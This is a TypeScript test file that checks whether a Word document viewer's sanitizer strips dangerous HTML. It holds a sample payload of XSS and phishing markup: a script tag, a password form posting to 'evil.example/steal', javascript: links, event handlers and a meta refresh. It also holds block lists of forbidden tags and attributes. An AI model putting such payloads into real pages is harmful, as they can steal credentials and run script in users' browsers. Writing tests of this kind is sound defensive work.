import assert from 'node:assert/strict'
import fs from 'node:fs'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import { createElement, type ComponentType } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { JSDOM } from 'jsdom'
import type { Config as DOMPurifyConfig } from 'dompurify'

// DOMPurify reads window/document at module initialization time, so set up JSDOM
// globals before dynamically importing WordViewStatusBar.tsx.
const dom = new JSDOM('<!doctype html><html><body></body></html>')
const { window: jsdomWindow } = dom
Object.defineProperty(globalThis, 'window', { value: jsdomWindow, configurable: true, writable: true })
Object.defineProperty(globalThis, 'document', { value: jsdomWindow.document, configurable: true, writable: true })
Object.defineProperty(globalThis, 'Node', { value: jsdomWindow.Node, configurable: true, writable: true })
Object.defineProperty(globalThis, 'Element', { value: jsdomWindow.Element, configurable: true, writable: true })
Object.defineProperty(globalThis, 'HTMLElement', { value: jsdomWindow.HTMLElement, configurable: true, writable: true })

interface WordOutlineItem {
  level: number
  text: string
  nodeId: string
  pos?: number
  ordinal?: number
}

interface WordViewSnapshot {
  html: string
  outline: WordOutlineItem[]
}

interface WordViewStatusBarModule {
  WORD_ALTERNATE_VIEW_PURIFY_CONFIG?: DOMPurifyConfig
  sanitizeWordAlternateViewHtml?: (html: string) => string
  WordAlternateView: ComponentType<{
    mode: 'outline' | 'reading' | 'web'
    snapshot: WordViewSnapshot
    zoom: number
    onOutlineSelect?: (item: WordOutlineItem) => void
  }>
}

const MALICIOUS_PAYLOAD = [
  '<h1>Quarterly Report</h1>',
  '<p>Hello <strong>world</strong> and <em>team</em>.</p>',
  '<table><tbody><tr><td>Cell A</td><td>Cell B</td></tr></tbody></table>',
  '<style>body { display: none !important; }</style>',
  '<script>window.__pwned = true</script>',
  '<form action="https://evil.example"><fieldset><legend>Sign In</legend>',
  '<input type="password" name="pw" autofocus>',
  '<textarea autofocus>secret</textarea>',
  '<select><option>opt-1</option></select>',
  '<button formaction="https://evil.example/steal" onclick="alert(1)">Submit</button>',
  '</fieldset></form>',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<object data="https://evil.example/a.swf"></object>',
  '<embed src="https://evil.example/a.swf">',
  '<base href="https://evil.example/">',
  '<link rel="stylesheet" href="https://evil.example/a.css">',
  '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  '<div data-spoof="1" data-testid="fake-view" onclick="alert(2)" onmouseover="alert(3)">',
  '<a href="https://example.com/docs" formaction="https://evil.example" srcdoc="<p>bad</p>">Safe Link</a>',
  '<a href="javascript:alert(4)">Bad Link</a>',
  '<img src="javascript:alert(5)" onerror="alert(6)" onload="alert(7)" alt="bad-img">',
  '</div>',
].join('')

const FORBIDDEN_TAGS = [
  'script',
  'style',
  'iframe',
  'object',
  'embed',
  'form',
  'input',
  'button',
  'textarea',
  'select',
  'option',
  'fieldset',
  'legend',
  'base',
  'link',
  'meta',
] as const

const FORBIDDEN_ATTRS = [
  'formaction',
  'srcdoc',
  'autofocus',
  'onerror',
  'onload',
  'onclick',
  'onmouseover',
] as const

interface DomAttrLike {
  name: string
}

interface DomElementLike {
  tagName: string
  attributes: ArrayLike<DomAttrLike>
  getAttribute(name: string): string | null
  textContent: string | null
  querySelector(selector: string): DomElementLike | null
  querySelectorAll(selector: string): ArrayLike<DomElementLike>
}

function parseFragment(html: string): DomElementLike {
  const root = jsdomWindow.document.createElement('div')
  root.innerHTML = html
  return root as unknown as DomElementLike
}

function assertSanitizedContent(container: DomElementLike, label: string): void {
  for (const tag of FORBIDDEN_TAGS) {
    assert.equal(container.querySelector(tag), null, `[${label}] Forbidden <${tag}> must be removed`)
  }
  for (const attr of FORBIDDEN_ATTRS) {
    assert.equal(container.querySelector(`[${attr}]`), null, `[${label}] Forbidden attribute "${attr}" must be removed`)
  }
  assert.equal(container.querySelector('[data-spoof]'), null, `[${label}] data-spoof attribute must be removed`)
  assert.equal(container.querySelector('[data-testid="fake-view"]'), null, `[${label}] spoofed data-testid must be removed`)

  for (const el of Array.from(container.querySelectorAll('*'))) {
    for (const attr of Array.from(el.attributes)) {
      assert.equal(
        attr.name.startsWith('data-'),
        false,
        `[${label}] Unexpected data-* attribute "${attr.name}" survived on <${el.tagName.toLowerCase()}>`,
      )
    }
  }

  for (const anchor of Array.from(container.querySelectorAll('a'))) {
    const href = anchor.getAttribute('href') ?? ''
    assert.equal(
      href.toLowerCase().startsWith('javascript:'),
      false,
      `[${label}] javascript: href must be stripped`,
    )
  }
  for (const img of Array.from(container.querySelectorAll('img'))) {
    const src = img.getAttribute('src') ?? ''
    assert.equal(
      src.toLowerCase().startsWith('javascript:'),
      false,
      `[${label}] javascript: src must be stripped`,
    )
  }

  assert.equal(container.querySelector('h1')?.textContent, 'Quarterly Report', `[${label}] <h1> preserved`)
  assert.equal(container.querySelector('p strong')?.textContent, 'world', `[${label}] <p><strong> preserved`)
  assert.equal(container.querySelector('p em')?.textContent, 'team', `[${label}] <p><em> preserved`)
  assert.equal(container.querySelectorAll('table td').length, 2, `[${label}] <table> cells preserved`)
  assert.equal(
    container.querySelector('a[href="https://example.com/docs"]')?.textContent,
    'Safe Link',
    `[${label}] Safe https link preserved`,
  )
}

async function main(): Promise<void> {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const moduleUrl = new URL('../src/lightweight-office/components/WordViewStatusBar.tsx', import.meta.url).href
  const mod = (await import(moduleUrl)) as WordViewStatusBarModule

  // 1. WordAlternateView in reading & web modes strips forbidden tags/attrs/data-* while keeping safe markup
  for (const mode of ['reading', 'web'] as const) {
    const markup = renderToStaticMarkup(
      createElement(mod.WordAlternateView, {
        mode,
        snapshot: { html: MALICIOUS_PAYLOAD, outline: [] },
        zoom: 1,
      }),
    )
    const rendered = parseFragment(markup)
    const content = rendered.querySelector('.word-alternate-content')
    assert.ok(content, `[${mode}] .word-alternate-content wrapper must render`)
    assertSanitizedContent(content, `WordAlternateView:${mode}`)
  }

  // 2. Shared config and sanitizer helper are exported and enforce strict rules
  assert.ok(mod.WORD_ALTERNATE_VIEW_PURIFY_CONFIG, 'WORD_ALTERNATE_VIEW_PURIFY_CONFIG must be exported')
  assert.equal(typeof mod.sanitizeWordAlternateViewHtml, 'function', 'sanitizeWordAlternateViewHtml must be exported')
  assert.deepEqual(
    mod.WORD_ALTERNATE_VIEW_PURIFY_CONFIG.USE_PROFILES,
    { html: true },
    'USE_PROFILES must restrict to HTML profile',
  )
  assert.equal(
    mod.WORD_ALTERNATE_VIEW_PURIFY_CONFIG.ALLOW_DATA_ATTR,
    false,
    'ALLOW_DATA_ATTR must be false',
  )
  for (const tag of FORBIDDEN_TAGS) {
    assert.ok(
      mod.WORD_ALTERNATE_VIEW_PURIFY_CONFIG.FORBID_TAGS?.includes(tag),
      `FORBID_TAGS must include "${tag}"`,
    )
  }
  for (const attr of FORBIDDEN_ATTRS) {
    assert.ok(
      mod.WORD_ALTERNATE_VIEW_PURIFY_CONFIG.FORBID_ATTR?.includes(attr),
      `FORBID_ATTR must include "${attr}"`,
    )
  }

  const sanitize = mod.sanitizeWordAlternateViewHtml
  assert.ok(sanitize, 'sanitizeWordAlternateViewHtml must be exported')
  const sanitizedDirect = sanitize(MALICIOUS_PAYLOAD)
  assertSanitizedContent(parseFragment(sanitizedDirect), 'sanitizeWordAlternateViewHtml')

  // 3. Outline mode stays unaffected and preserves React tree items and trusted data-outline-* attributes
  {
    const outlineMarkup = renderToStaticMarkup(
      createElement(mod.WordAlternateView, {
        mode: 'outline',
        snapshot: {
          html: MALICIOUS_PAYLOAD,
          outline: [
            { level: 1, text: 'Chapter 1', nodeId: 'h-1', pos: 0, ordinal: 0 },
            { level: 2, text: 'Section 1.1', nodeId: 'h-2', pos: 12, ordinal: 1 },
          ],
        },
        zoom: 1,
        onOutlineSelect: () => {},
      }),
    )
    const outlineRoot = parseFragment(outlineMarkup)
    assert.equal(outlineRoot.querySelector('.word-alternate-content'), null, 'Outline mode must not render HTML surface')
    const items = outlineRoot.querySelectorAll('[data-outline-index]')
    assert.equal(items.length, 2, 'Outline mode renders both outline items')
    assert.equal(items[0].getAttribute('data-outline-level'), '1')
    assert.equal(items[1].getAttribute('data-outline-level'), '2')
    assert.ok(items[0].textContent?.includes('Chapter 1'))
    assert.ok(items[1].textContent?.includes('Section 1.1'))
  }

  // 4. Upstream WordEditor.tsx delegates snapshot sanitization to sanitizeWordAlternateViewHtml
  {
    const wordEditorSource = fs.readFileSync(
      path.join(root, 'src', 'lightweight-office', 'editors', 'WordEditor.tsx'),
      'utf8',
    )
    assert.match(
      wordEditorSource,
      /sanitizeWordAlternateViewHtml\s*\(\s*editor\.doc\.getHtml\(\s*\{\s*\}\s*\)\s*\)/,
      'WordEditor.tsx must sanitize view snapshots via sanitizeWordAlternateViewHtml',
    )
    assert.doesNotMatch(
      wordEditorSource,
      /DOMPurify\.sanitize\s*\(/,
      'WordEditor.tsx must not keep a weaker inline DOMPurify.sanitize call',
    )
  }

  console.log('ALL WORD ALTERNATE VIEW SANITIZATION TESTS PASSED!')
}

main().catch((err) => {
  console.error(err)
  process.exit(1)
})
